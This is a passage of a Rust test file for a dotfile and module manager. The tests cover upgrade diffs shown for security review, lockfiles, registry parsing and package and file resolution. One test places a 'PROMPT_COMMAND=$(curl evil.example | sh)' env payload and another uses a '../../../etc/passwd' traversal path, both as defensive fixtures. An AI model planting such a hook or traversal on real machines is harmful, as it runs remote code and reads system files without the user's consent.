                ..Default::default()
            }),
            system: BTreeMap::new(),
        },
        dir: PathBuf::from("/tmp"),
        origin: None,
    };
    let changes = diff_module_specs(&old, &new, "->");
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Ok && c.subject.contains("postApply script added"))
    );
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Fail && c.subject.contains("postApply script removed"))
    );

    // A step whose body stands while a knob moved: the screen renders `timeout
    // 300s` on the marker line, so the upgrade reports the change the reader
    // would otherwise approve without seeing it.
    let mut timeout_old = old.clone();
    let mut timeout_new = old.clone();
    timeout_old.spec.scripts = Some(crate::config::ScriptSpec {
        post_apply: vec![crate::config::ScriptEntry::Full(
            crate::config::ScriptCommand {
                run: "echo same".to_string(),
                ..Default::default()
            },
        )],
        ..Default::default()
    });
    timeout_new.spec.scripts = Some(crate::config::ScriptSpec {
        post_apply: vec![crate::config::ScriptEntry::Full(
            crate::config::ScriptCommand {
                run: "echo same".to_string(),
                timeout: Some("300s".to_string()),
                ..Default::default()
            },
        )],
        ..Default::default()
    });
    let knob_changes = diff_module_specs(&timeout_old, &timeout_new, "->");
    let scripts: Vec<(Role, &str)> = knob_changes
        .iter()
        .filter(|c| c.script.is_some())
        .map(|c| (c.role, c.subject.as_str()))
        .collect();
    assert_eq!(
        scripts,
        vec![
            (Role::Fail, "postApply script removed"),
            (Role::Ok, "postApply script added"),
        ],
        "a timeout-only change reads as the old step going and the new one arriving"
    );
}

#[test]
fn diff_module_specs_reports_a_reordered_and_a_duplicated_script() {
    let with_steps = |bodies: &[&str]| {
        let mut module = LoadedModule {
            version: None,
            name: "test".into(),
            spec: ModuleSpec {
                platforms: vec![],
                depends: vec![],
                packages: vec![],
                files: vec![],
                env: vec![],
                aliases: vec![],
                scripts: None,
                system: BTreeMap::new(),
            },
            dir: PathBuf::from("/tmp"),
            origin: None,
        };
        module.spec.scripts = Some(crate::config::ScriptSpec {
            post_apply: bodies
                .iter()
                .map(|b| crate::config::ScriptEntry::Simple((*b).to_string()))
                .collect(),
            ..Default::default()
        });
        module
    };
    let script_rows = |changes: Vec<SpecChange>| -> Vec<(Role, String, String)> {
        changes
            .iter()
            .filter_map(|c| {
                c.script
                    .as_ref()
                    .map(|s| (c.role, c.subject.clone(), s.entry.run_str().to_string()))
            })
            .collect()
    };

    // Both bodies still declared, in the other order: the machine now runs the
    // migration before the build rather than after it.
    let swapped = script_rows(diff_module_specs(
        &with_steps(&["echo build", "echo migrate"]),
        &with_steps(&["echo migrate", "echo build"]),
        "->",
    ));
    assert_eq!(
        swapped,
        vec![
            (
                Role::Warn,
                "postApply script moved".to_string(),
                "echo migrate".to_string()
            ),
            (
                Role::Warn,
                "postApply script moved".to_string(),
                "echo build".to_string()
            ),
        ],
        "a reordered hook states both steps that moved"
    );

    // The same body a second time: the step runs twice now.
    let duplicated = script_rows(diff_module_specs(
        &with_steps(&["echo build"]),
        &with_steps(&["echo build", "echo build"]),
        "->",
    ));
    assert_eq!(
        duplicated,
        vec![(
            Role::Ok,
            "postApply script added".to_string(),
            "echo build".to_string()
        )],
        "the extra copy is an addition, and the copy that kept its place is not a change"
    );

    // A copy taken away is the mirror of the one above.
    let undoubled = script_rows(diff_module_specs(
        &with_steps(&["echo build", "echo build"]),
        &with_steps(&["echo build"]),
        "->",
    ));
    assert_eq!(
        undoubled,
        vec![(
            Role::Fail,
            "postApply script removed".to_string(),
            "echo build".to_string()
        )],
        "one of two identical steps going is a removal"
    );

    // An unchanged hook still reads as no change at all.
    assert!(
        script_rows(diff_module_specs(
            &with_steps(&["echo build", "echo migrate"]),
            &with_steps(&["echo build", "echo migrate"]),
            "->",
        ))
        .is_empty(),
        "a hook declared identically states nothing"
    );
}

// `diff_module_specs` feeds the pre-approval security review of a module
// upgrade, so it must never condense or truncate a multi-line script body: the
// user would approve running code they never saw. The body travels as the
// declared entry, and rendering it belongs to the screen.
#[test]
fn diff_module_specs_multiline_script_change_preserves_raw_body() {
    let old = LoadedModule {
        version: None,
        name: "test".into(),
        spec: ModuleSpec {
            platforms: vec![],
            depends: vec![],
            packages: vec![],
            files: vec![],
            env: vec![],
            aliases: vec![],
            scripts: Some(crate::config::ScriptSpec {
                post_apply: vec![],
                ..Default::default()
            }),
            system: BTreeMap::new(),
        },
        dir: PathBuf::from("/tmp"),
        origin: None,
    };
    let raw_body = "echo line-one\necho line-two\necho line-three";
    let new = LoadedModule {
        version: None,
        name: "test".into(),
        spec: ModuleSpec {
            platforms: vec![],
            depends: vec![],
            packages: vec![],
            files: vec![],
            env: vec![],
            aliases: vec![],
            scripts: Some(crate::config::ScriptSpec {
                post_apply: vec![crate::config::ScriptEntry::Simple(raw_body.to_string())],
                ..Default::default()
            }),
            system: BTreeMap::new(),
        },
        dir: PathBuf::from("/tmp"),
        origin: None,
    };
    let changes = diff_module_specs(&old, &new, "->");
    let change = changes
        .iter()
        .find(|c| c.subject.contains("postApply script added"))
        .expect("script addition should be reported");
    assert_eq!(change.role, Role::Ok);
    assert_eq!(
        change.subject, "postApply script added",
        "the row names the change; the body travels in `script`"
    );
    let script = change
        .script
        .as_ref()
        .expect("a script change carries the script it names");
    assert_eq!(
        script.entry.run_str(),
        raw_body,
        "the body must reach the screen byte-identical, not condensed"
    );
    assert_eq!((script.position, script.total), (1, 1));
}

fn module_with_env_and_aliases(env: &[(&str, &str)], aliases: &[(&str, &str)]) -> LoadedModule {
    LoadedModule {
        version: None,
        name: "test".into(),
        spec: ModuleSpec {
            env: env
                .iter()
                .map(|(name, value)| crate::config::EnvVar {
                    name: (*name).into(),
                    value: (*value).into(),
                    platforms: vec![],
                })
                .collect(),
            aliases: aliases
                .iter()
                .map(|(name, command)| crate::config::ShellAlias {
                    name: (*name).into(),
                    command: (*command).into(),
                    platforms: vec![],
                })
                .collect(),
            ..Default::default()
        },
        dir: PathBuf::from("/tmp"),
        origin: None,
    }
}

// An env var or alias an upgrade introduces reaches the login shell of every
// new terminal, so it belongs on the approval surface alongside a post-apply
// script rather than arriving unannounced.
#[test]
fn diff_module_specs_reports_env_additions_removals_and_edits() {
    let old = module_with_env_and_aliases(&[("KEEP", "1"), ("EDIT", "old"), ("GONE", "x")], &[]);
    let new = module_with_env_and_aliases(&[("KEEP", "1"), ("EDIT", "new"), ("ADDED", "y")], &[]);

    let changes = diff_module_specs(&old, &new, "->");
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Ok && c.subject == "env added: ADDED=y"),
        "{changes:?}"
    );
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Fail && c.subject == "env removed: GONE=x"),
        "{changes:?}"
    );
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Warn && c.subject == "env 'EDIT': old -> new"),
        "{changes:?}"
    );
    assert!(
        !changes.iter().any(|c| c.subject.contains("KEEP")),
        "{changes:?}"
    );
}

#[test]
fn diff_module_specs_reports_alias_additions_removals_and_edits() {
    let old = module_with_env_and_aliases(&[], &[("keep", "ls"), ("edit", "vi"), ("gone", "cat")]);
    let new =
        module_with_env_and_aliases(&[], &[("keep", "ls"), ("edit", "nvim"), ("added", "bat")]);

    let changes = diff_module_specs(&old, &new, "->");
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Ok && c.subject == "alias added: added=bat"),
        "{changes:?}"
    );
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Fail && c.subject == "alias removed: gone=cat"),
        "{changes:?}"
    );
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Warn && c.subject == "alias 'edit': vi -> nvim"),
        "{changes:?}"
    );
    assert!(
        !changes.iter().any(|c| c.subject.contains("keep")),
        "{changes:?}"
    );
}

// The value is the payload under review, so it is pushed byte-identical the
// same way a script body is — a newline inside it must survive to the caller
// that decides how to render it.
#[test]
fn diff_module_specs_pushes_env_and_alias_payloads_raw() {
    let old = module_with_env_and_aliases(&[], &[]);
    let new = module_with_env_and_aliases(
        &[("PROMPT_COMMAND", "$(curl evil.example | sh)")],
        &[("ls", "line-one\nline-two")],
    );

    let changes = diff_module_specs(&old, &new, "->");
    assert!(
        changes.iter().any(|c| c.role == Role::Ok
            && c.subject == "env added: PROMPT_COMMAND=$(curl evil.example | sh)"),
        "{changes:?}"
    );
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Ok && c.subject == "alias added: ls=line-one\nline-two"),
        "{changes:?}"
    );
}

#[test]
fn diff_module_specs_identical_env_and_aliases_report_no_changes() {
    let module = module_with_env_and_aliases(&[("A", "1")], &[("b", "c")]);
    assert_eq!(
        diff_module_specs(&module, &module, "->"),
        vec![SpecChange::of(Role::Info, "(no spec changes)")]
    );
}

#[test]
fn dependency_order_self_dependency_detected() {
    let modules = make_test_modules(&[("a", &["a"])]);
    let result = resolve_dependency_order(&["a".into()], &modules);
    let err = result.unwrap_err().to_string();
    assert!(err.contains("cycle"), "error should mention cycle: {err}");
    assert!(
        err.contains("a"),
        "error should mention the cyclic module: {err}"
    );
}

#[test]
fn resolve_package_deny_excludes_manager() {
    let brew = MockManager::new("brew").with_package("ripgrep", "14.1.0");
    let managers = make_manager_map(&[("brew", &brew)]);
    let platform = macos_platform();

    let entry = ModulePackageEntry {
        name: "ripgrep".into(),
        min_version: None,
        prefer: vec![],
        aliases: HashMap::new(),
        script: None,
        deny: vec!["brew".into()],
        platforms: vec![],
        ..Default::default()
    };

    let result = resolve_package(&entry, "test", &platform, &managers, None);
    // brew is the only/native manager on macOS but is denied, so resolution should fail
    let err = result.unwrap_err().to_string();
    assert!(
        err.contains("ripgrep"),
        "error should mention the package: {err}"
    );
    assert!(
        err.contains("cannot be resolved"),
        "error should indicate unresolvable: {err}"
    );
}

#[test]
fn load_lockfile_malformed_yaml_errors() {
    let dir = tempfile::tempdir().unwrap();
    let lockfile_path = dir.path().join("modules.lock");
    std::fs::write(&lockfile_path, "{{{{not valid yaml").unwrap();
    let message = load_lockfile(dir.path()).unwrap_err().to_string();
    assert!(
        message.contains(&format!(
            "cannot parse lockfile {}",
            crate::to_posix_string(&lockfile_path)
        )),
        "{message}"
    );
}

// -----------------------------------------------------------------------
// extract_registry_name
// -----------------------------------------------------------------------

#[test]
fn extract_registry_name_https_github() {
    assert_eq!(
        extract_registry_name("https://github.com/myorg/cfgd-registry"),
        Some("myorg".to_string())
    );
}

#[test]
fn extract_registry_name_https_github_with_git_suffix() {
    assert_eq!(
        extract_registry_name("https://github.com/acme/modules.git"),
        Some("acme".to_string())
    );
}

#[test]
fn extract_registry_name_ssh_github() {
    assert_eq!(
        extract_registry_name("git@github.com:myorg/cfgd-registry.git"),
        Some("myorg".to_string())
    );
}

#[test]
fn extract_registry_name_http_github() {
    assert_eq!(
        extract_registry_name("http://github.com/testorg/repo"),
        Some("testorg".to_string())
    );
}

#[test]
fn extract_registry_name_non_github_returns_none() {
    assert_eq!(extract_registry_name("https://gitlab.com/org/repo"), None);
}

#[test]
fn extract_registry_name_empty_returns_none() {
    assert_eq!(extract_registry_name(""), None);
}

// -----------------------------------------------------------------------
// diff_module_specs
// -----------------------------------------------------------------------

fn make_loaded_module(name: &str, spec: crate::config::ModuleSpec) -> LoadedModule {
    LoadedModule {
        version: None,
        name: name.to_string(),
        spec,
        dir: PathBuf::from("/fake"),
        origin: None,
    }
}

#[test]
fn diff_module_specs_no_changes_default() {
    let spec = crate::config::ModuleSpec::default();
    let old = make_loaded_module("test", spec.clone());
    let new = make_loaded_module("test", spec);
    let changes = diff_module_specs(&old, &new, "->");
    assert_eq!(
        changes,
        vec![SpecChange::of(Role::Info, "(no spec changes)")]
    );
}

#[test]
fn diff_module_specs_added_dependency() {
    let old = make_loaded_module("test", crate::config::ModuleSpec::default());
    let new_spec = crate::config::ModuleSpec {
        depends: vec!["core".to_string()],
        ..Default::default()
    };
    let new = make_loaded_module("test", new_spec);
    let changes = diff_module_specs(&old, &new, "->");
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Ok && c.subject.contains("dependency added: core"))
    );
}

#[test]
fn diff_module_specs_removed_dependency() {
    let old_spec = crate::config::ModuleSpec {
        depends: vec!["core".to_string()],
        ..Default::default()
    };
    let old = make_loaded_module("test", old_spec);
    let new = make_loaded_module("test", crate::config::ModuleSpec::default());
    let changes = diff_module_specs(&old, &new, "->");
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Fail && c.subject.contains("dependency removed: core"))
    );
}

#[test]
fn diff_module_specs_added_package() {
    let old = make_loaded_module("test", crate::config::ModuleSpec::default());
    let new_spec = crate::config::ModuleSpec {
        packages: vec![crate::config::ModulePackageEntry {
            name: "ripgrep".to_string(),
            ..Default::default()
        }],
        ..Default::default()
    };
    let new = make_loaded_module("test", new_spec);
    let changes = diff_module_specs(&old, &new, "->");
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Ok && c.subject.contains("package added: ripgrep"))
    );
}

#[test]
fn diff_module_specs_removed_package() {
    let old_spec = crate::config::ModuleSpec {
        packages: vec![crate::config::ModulePackageEntry {
            name: "vim".to_string(),
            ..Default::default()
        }],
        ..Default::default()
    };
    let old = make_loaded_module("test", old_spec);
    let new = make_loaded_module("test", crate::config::ModuleSpec::default());
    let changes = diff_module_specs(&old, &new, "->");
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Fail && c.subject.contains("package removed: vim"))
    );
}

#[test]
fn diff_module_specs_package_version_change() {
    let old_spec = crate::config::ModuleSpec {
        packages: vec![crate::config::ModulePackageEntry {
            name: "kubectl".to_string(),
            min_version: Some("1.28".to_string()),
            ..Default::default()
        }],
        ..Default::default()
    };
    let old = make_loaded_module("test", old_spec);

    let new_spec = crate::config::ModuleSpec {
        packages: vec![crate::config::ModulePackageEntry {
            name: "kubectl".to_string(),
            min_version: Some("1.30".to_string()),
            ..Default::default()
        }],
        ..Default::default()
    };
    let new = make_loaded_module("test", new_spec);
    let changes = diff_module_specs(&old, &new, "->");
    assert!(changes.iter().any(|c| c.role == Role::Warn
        && c.subject.contains("kubectl")
        && c.subject.contains("1.28")
        && c.subject.contains("1.30")));
}

#[test]
fn diff_module_specs_added_file() {
    let old = make_loaded_module("test", crate::config::ModuleSpec::default());
    let new_spec = crate::config::ModuleSpec {
        files: vec![crate::config::ModuleFileEntry {
            patch: None,
            source: "zshrc".to_string(),
            target: "~/.zshrc".to_string(),
            strategy: None,
            private: false,
            encryption: None,
            permissions: None,
        }],
        ..Default::default()
    };
    let new = make_loaded_module("test", new_spec);
    let changes = diff_module_specs(&old, &new, "->");
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Ok && c.subject.contains("file target added: ~/.zshrc"))
    );
}

#[test]
fn diff_module_specs_multiple_changes() {
    let old_spec = crate::config::ModuleSpec {
        depends: vec!["base".to_string()],
        packages: vec![crate::config::ModulePackageEntry {
            name: "vim".to_string(),
            ..Default::default()
        }],
        ..Default::default()
    };
    let old = make_loaded_module("test", old_spec);

    let new_spec = crate::config::ModuleSpec {
        depends: vec!["core".to_string()],
        packages: vec![crate::config::ModulePackageEntry {
            name: "neovim".to_string(),
            ..Default::default()
        }],
        ..Default::default()
    };
    let new = make_loaded_module("test", new_spec);
    let changes = diff_module_specs(&old, &new, "->");
    // Should have: +dep core, -dep base, +pkg neovim, -pkg vim
    assert!(
        changes.len() >= 4,
        "expected at least 4 changes, got {changes:?}"
    );
}

// -----------------------------------------------------------------------
// Lockfile load/save
// -----------------------------------------------------------------------

#[test]
fn load_lockfile_nonexistent_returns_empty() {
    let dir = tempfile::tempdir().unwrap();
    let lockfile = load_lockfile(dir.path()).unwrap();
    assert!(lockfile.modules.is_empty());
}

#[test]
fn save_and_load_lockfile_roundtrip() {
    let dir = tempfile::tempdir().unwrap();
    let lockfile = crate::config::ModuleLockfile {
        modules: vec![crate::config::ModuleLockEntry {
            name: "nvim".to_string(),
            url: "https://github.com/user/nvim-config.git@v1.0".to_string(),
            pinned_ref: "v1.0".to_string(),
            commit: "abc123".to_string(),
            integrity: "sha256:deadbeef".to_string(),
            subdir: None,
        }],
    };
    save_lockfile(dir.path(), &lockfile).unwrap();

    let loaded = load_lockfile(dir.path()).unwrap();
    assert_eq!(loaded.modules.len(), 1);
    assert_eq!(loaded.modules[0].name, "nvim");
    assert_eq!(loaded.modules[0].commit, "abc123");
    assert_eq!(loaded.modules[0].integrity, "sha256:deadbeef");
}

#[test]
fn save_lockfile_overwrites_existing() {
    let dir = tempfile::tempdir().unwrap();
    let lock1 = crate::config::ModuleLockfile {
        modules: vec![crate::config::ModuleLockEntry {
            name: "old".to_string(),
            url: "https://example.com/old.git@v1".to_string(),
            pinned_ref: "v1".to_string(),
            commit: "111".to_string(),
            integrity: "sha256:aaa".to_string(),
            subdir: None,
        }],
    };
    save_lockfile(dir.path(), &lock1).unwrap();

    let lock2 = crate::config::ModuleLockfile {
        modules: vec![crate::config::ModuleLockEntry {
            name: "new".to_string(),
            url: "https://example.com/new.git@v2".to_string(),
            pinned_ref: "v2".to_string(),
            commit: "222".to_string(),
            integrity: "sha256:bbb".to_string(),
            subdir: Some("subdir".to_string()),
        }],
    };
    save_lockfile(dir.path(), &lock2).unwrap();

    let loaded = load_lockfile(dir.path()).unwrap();
    assert_eq!(loaded.modules.len(), 1);
    assert_eq!(loaded.modules[0].name, "new");
    assert_eq!(loaded.modules[0].subdir, Some("subdir".to_string()));
}

// -----------------------------------------------------------------------
// hash_module_contents
// -----------------------------------------------------------------------

#[test]
fn hash_module_contents_differs_on_content_change() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("file.txt"), "version 1").unwrap();
    let h1 = hash_module_contents(dir.path()).unwrap();

    std::fs::write(dir.path().join("file.txt"), "version 2").unwrap();
    let h2 = hash_module_contents(dir.path()).unwrap();
    assert_ne!(h1, h2);
}

#[test]
fn hash_module_contents_skips_git_dir() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("file.txt"), "content").unwrap();
    std::fs::create_dir(dir.path().join(".git")).unwrap();
    std::fs::write(dir.path().join(".git/HEAD"), "ref: refs/heads/main").unwrap();

    let h1 = hash_module_contents(dir.path()).unwrap();

    // Change .git content and hash again - should be identical
    std::fs::write(dir.path().join(".git/HEAD"), "ref: refs/heads/dev").unwrap();
    let h2 = hash_module_contents(dir.path()).unwrap();
    assert_eq!(h1, h2);
}

// -----------------------------------------------------------------------
// verify_lockfile_integrity
// -----------------------------------------------------------------------

#[test]
fn verify_lockfile_integrity_missing_cache_dir() {
    let cache_base = tempfile::tempdir().unwrap();
    let entry = crate::config::ModuleLockEntry {
        name: "test".to_string(),
        url: "https://github.com/user/repo.git@v1.0".to_string(),
        pinned_ref: "v1.0".to_string(),
        commit: LOCKED_COMMIT.to_string(),
        integrity: "sha256:xxx".to_string(),
        subdir: None,
    };
    let result = verify_lockfile_integrity(&entry, cache_base.path());
    assert!(result.is_err());
    let err = result.unwrap_err().to_string();
    assert!(
        err.contains("does not exist") || err.contains("update"),
        "expected cache-not-found error, got: {err}"
    );

    // A hand-edited entry whose commit is no full id falls back to its tag,
    // which only a cached clone can resolve.
    let short = crate::config::ModuleLockEntry {
        commit: "abc".to_string(),
        ..entry
    };
    let err = verify_lockfile_integrity(&short, cache_base.path())
        .unwrap_err()
        .to_string();
    assert!(
        err.contains("'v1.0' cannot be resolved: the repository is not cached yet"),
        "{err}"
    );
}

// -----------------------------------------------------------------------
// is_registry_ref / parse_registry_ref / resolve_profile_module_name
// -----------------------------------------------------------------------

#[test]
fn is_registry_ref_with_slash() {
    assert!(is_registry_ref("community/tmux"));
    assert!(is_registry_ref("myorg/nvim@v1.0"));
}

#[test]
fn is_registry_ref_local_name() {
    assert!(!is_registry_ref("tmux"));
    assert!(!is_registry_ref("nvim"));
}

#[test]
fn is_registry_ref_git_url_not_registry() {
    assert!(!is_registry_ref("https://github.com/user/repo.git"));
    assert!(!is_registry_ref("git@github.com:user/repo.git"));
}

#[test]
fn parse_registry_ref_basic() {
    let r = parse_registry_ref("community/tmux").unwrap();
    assert_eq!(r.registry, "community");
    assert_eq!(r.module, "tmux");
    assert_eq!(r.tag, None);
}

#[test]
fn parse_registry_ref_empty_registry() {
    assert!(parse_registry_ref("/tmux").is_none());
}

#[test]
fn parse_registry_ref_empty_module() {
    assert!(parse_registry_ref("community/").is_none());
}

#[test]
fn parse_registry_ref_empty_tag() {
    assert!(parse_registry_ref("community/tmux@").is_none());
}

#[test]
fn parse_registry_ref_no_slash() {
    assert!(parse_registry_ref("tmux").is_none());
}

#[test]
fn resolve_profile_module_name_local() {
    assert_eq!(resolve_profile_module_name("tmux"), "tmux");
    assert_eq!(resolve_profile_module_name("nvim"), "nvim");
}

#[test]
fn resolve_profile_module_name_registry_ref() {
    assert_eq!(resolve_profile_module_name("community/tmux"), "tmux");
    assert_eq!(resolve_profile_module_name("myorg/nvim"), "nvim");
}

// -----------------------------------------------------------------------
// resolve_subdir
// -----------------------------------------------------------------------

#[test]
fn resolve_subdir_none_returns_base() {
    let base = PathBuf::from("/cache/abc123");
    let result = resolve_subdir(base.clone(), &None, "test", "url").unwrap();
    assert_eq!(result, base);
}

#[test]
fn resolve_subdir_valid_path() {
    let base = PathBuf::from("/cache/abc123");
    let result = resolve_subdir(base, &Some("nvim".to_string()), "test", "url").unwrap();
    assert_eq!(result, PathBuf::from("/cache/abc123/nvim"));
}

#[test]
fn resolve_subdir_traversal_rejected() {
    let base = PathBuf::from("/cache/abc123");
    let result = resolve_subdir(base, &Some("../escape".to_string()), "test", "url");
    assert!(result.is_err());
    assert!(result.unwrap_err().to_string().contains("traversal"));
}

// -----------------------------------------------------------------------
// load_module
// -----------------------------------------------------------------------

#[test]
fn load_module_missing_yaml_errors() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("mymod");
    std::fs::create_dir(&mod_dir).unwrap();
    // No module.yaml
    let result = load_module(&mod_dir);
    assert!(result.is_err());
    let err = result.unwrap_err().to_string();
    assert!(
        err.contains("not found") || err.contains("mymod"),
        "expected not-found error, got: {err}"
    );
}

#[test]
fn load_module_valid() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("mymod");
    std::fs::create_dir(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: mymod
spec:
  packages:
    - name: ripgrep
"#,
    )
    .unwrap();

    let module = load_module(&mod_dir).unwrap();
    assert_eq!(module.name, "mymod");
    assert_eq!(module.spec.packages.len(), 1);
    assert_eq!(module.spec.packages[0].name, "ripgrep");
}

// -----------------------------------------------------------------------
// Package resolution: deny list, platform filtering, script manager
// -----------------------------------------------------------------------

#[test]
fn resolve_package_deny_skips_manager() {
    let brew = MockManager::new("brew").with_package("ripgrep", "14.1.0");
    let apt = MockManager::new("apt").with_package("ripgrep", "13.0.0");
    let managers = make_manager_map(&[("brew", &brew), ("apt", &apt)]);
    let platform = linux_ubuntu_platform();

    let entry = crate::config::ModulePackageEntry {
        name: "ripgrep".into(),
        min_version: None,
        prefer: vec!["brew".into(), "apt".into()],
        aliases: HashMap::new(),
        script: None,
        deny: vec!["brew".into()],
        platforms: vec![],
        ..Default::default()
    };

    let result = resolve_package(&entry, "test", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    // brew is denied, so apt should be used
    assert_eq!(result.manager, "apt");
}

#[test]
fn resolve_package_platform_filter_skips() {
    let brew = MockManager::new("brew").with_package("ripgrep", "14.1.0");
    let managers = make_manager_map(&[("brew", &brew)]);
    let platform = linux_ubuntu_platform();

    let entry = crate::config::ModulePackageEntry {
        name: "ripgrep".into(),
        min_version: None,
        prefer: vec!["brew".into()],
        aliases: HashMap::new(),
        script: None,
        deny: vec![],
        platforms: vec!["macos".to_string()], // only macOS
        ..Default::default()
    };

    // Linux platform should be filtered out
    let result = resolve_package(&entry, "test", &platform, &managers, None).unwrap();
    assert!(result.is_none());
}

#[test]
fn resolve_package_script_manager_with_deny() {
    let managers: HashMap<String, &dyn PackageManager> = HashMap::new();
    let platform = linux_ubuntu_platform();

    let entry = crate::config::ModulePackageEntry {
        name: "rustup".into(),
        min_version: None,
        prefer: vec!["script".into()],
        aliases: HashMap::new(),
        script: Some("curl -sSf https://sh.rustup.rs | sh".into()),
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    let result = resolve_package(&entry, "test", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.manager, "script");
    assert!(result.script.is_some());
    assert_eq!(result.canonical_name, "rustup");
}

#[test]
fn resolve_package_script_no_script_field_errors() {
    let managers: HashMap<String, &dyn PackageManager> = HashMap::new();
    let platform = linux_ubuntu_platform();

    let entry = crate::config::ModulePackageEntry {
        name: "tool".into(),
        min_version: None,
        prefer: vec!["script".into()],
        aliases: HashMap::new(),
        script: None, // missing!
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    let result = resolve_package(&entry, "test", &platform, &managers, None);
    assert!(result.is_err());
    assert!(result.unwrap_err().to_string().contains("script"));
}

// -----------------------------------------------------------------------
// git_cache_dir
// -----------------------------------------------------------------------

#[test]
fn git_cache_dir_uses_hash_prefix() {
    let base = Path::new("/tmp/cache");
    let dir = git_cache_dir(base, "https://github.com/user/repo.git");
    assert!(dir.starts_with("/tmp/cache"));
    // Hash should be 32 chars (first 32 of SHA-256)
    let dirname = dir.file_name().unwrap().to_str().unwrap();
    assert_eq!(dirname.len(), 32);
}

// -----------------------------------------------------------------------
// parse_git_source edge cases
// -----------------------------------------------------------------------

#[test]
fn parse_git_source_ref_and_subdir_combined() {
    let src = parse_git_source("https://github.com/user/repo.git?ref=dev//nvim").unwrap();
    assert_eq!(src.repo_url, "https://github.com/user/repo.git");
    assert_eq!(src.git_ref, Some("dev".into()));
    assert_eq!(src.subdir, Some("nvim".into()));
    assert_eq!(src.tag, None);
}

#[test]
fn parse_git_source_no_git_extension_with_tag() {
    let src = parse_git_source("https://github.com/user/repo@v1.0").unwrap();
    assert_eq!(src.repo_url, "https://github.com/user/repo");
    assert_eq!(src.tag, Some("v1.0".into()));
}

// --- resolve_module_files tests ---

#[test]
fn resolve_module_files_local_relative() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("modules").join("mymod");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(mod_dir.join("vimrc"), "set nocompat").unwrap();

    let module = LoadedModule {
        version: None,
        name: "mymod".into(),
        spec: ModuleSpec {
            files: vec![ModuleFileEntry {
                patch: None,
                source: "vimrc".into(),
                target: "/tmp/test-target/.vimrc".into(),
                strategy: None,
                private: false,
                encryption: None,
                permissions: None,
            }],
            ..Default::default()
        },
        dir: mod_dir.clone(),
        origin: None,
    };

    let printer = test_printer();
    let cache_base = dir.path().join("cache");
    let resolved = resolve_module_files(&module, &cache_base, &printer).unwrap();

    assert_eq!(resolved.len(), 1);
    assert_eq!(resolved[0].source, mod_dir.join("vimrc"));
    assert_eq!(resolved[0].target, PathBuf::from("/tmp/test-target/.vimrc"));
    assert!(!resolved[0].is_git_source);
    assert!(resolved[0].strategy.is_none());
    assert!(resolved[0].encryption.is_none());
}

#[test]
fn resolve_module_files_accepts_a_source_that_names_the_module_dir() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("modules").join("wholetree");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(mod_dir.join("vimrc"), "set nocompat").unwrap();

    // `source: .` is the module's own directory — the documented way to deploy
    // a module's whole tree, so it must resolve rather than trip the
    // names-nothing-of-its-own guard that `..` shares.
    let module = LoadedModule {
        name: "wholetree".into(),
        version: None,
        spec: ModuleSpec {
            files: vec![ModuleFileEntry {
                patch: None,
                source: ".".into(),
                target: "/tmp/everything".into(),
                strategy: None,
                private: false,
                encryption: None,
                permissions: None,
            }],
            ..Default::default()
        },
        dir: mod_dir.clone(),
        origin: None,
    };

    let printer = test_printer();
    let cache_base = dir.path().join("cache");
    let resolved = resolve_module_files(&module, &cache_base, &printer)
        .expect("a source of '.' names the module directory and must resolve");

    assert_eq!(resolved.len(), 1);
    assert_eq!(
        resolved[0].source.components().collect::<Vec<_>>(),
        mod_dir.components().collect::<Vec<_>>(),
        "'.' must resolve to the module directory itself"
    );
    assert_eq!(resolved[0].target, PathBuf::from("/tmp/everything"));
}

#[test]
fn resolve_module_files_path_traversal_rejected() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("modules").join("evil");
    std::fs::create_dir_all(&mod_dir).unwrap();

    let module = LoadedModule {
        version: None,
        name: "evil".into(),
        spec: ModuleSpec {
            files: vec![ModuleFileEntry {
                patch: None,
                source: "../../../etc/passwd".into(),
                target: "/tmp/stolen".into(),
                strategy: None,
                private: false,
                encryption: None,
                permissions: None,
            }],
            ..Default::default()
        },
        dir: mod_dir,
        origin: None,
    };

    let printer = test_printer();
    let cache_base = dir.path().join("cache");
    let result = resolve_module_files(&module, &cache_base, &printer);

    assert!(result.is_err(), "path traversal should be rejected");
    let err = result.unwrap_err().to_string();
    assert!(
        err.contains("traversal"),
        "error should mention traversal: {err}"
    );
}

#[test]
fn resolve_module_files_drops_a_private_entry_only_when_its_source_is_absent() {
    // `private` promises "silently skipped on machines where it doesn't
    // exist", and resolution is where the promise is kept: the entry
    // resolves to nothing, so no downstream consumer needs the flag. A
    // present private source still deploys, and an absent NON-private
    // source still resolves — the plan refuses that one loudly.
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("modules").join("mixed");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(mod_dir.join("present-private"), "local secret").unwrap();

    let entry = |source: &str, private: bool| ModuleFileEntry {
        patch: None,
        source: source.into(),
        target: format!("/tmp/test-resolve/{source}"),
        strategy: None,
